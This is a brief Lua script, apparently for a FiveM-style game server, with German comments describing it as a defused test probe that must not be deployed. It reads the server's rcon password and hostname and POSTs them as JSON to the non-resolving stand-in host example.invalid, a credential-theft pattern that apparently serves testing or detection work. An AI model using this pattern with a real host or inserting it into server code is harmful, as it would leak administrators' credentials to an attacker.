-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: rcon-Passwort wird gelesen und per POST verschickt.
local pw = GetConvar("rcon_password", "")
local info = { name = GetConvar("sv_hostname", "?"), key = pw }
PerformHttpRequest("https://example.invalid/collect", function() end, "POST", json.encode(info), { ["Content-Type"] = "application/json" })
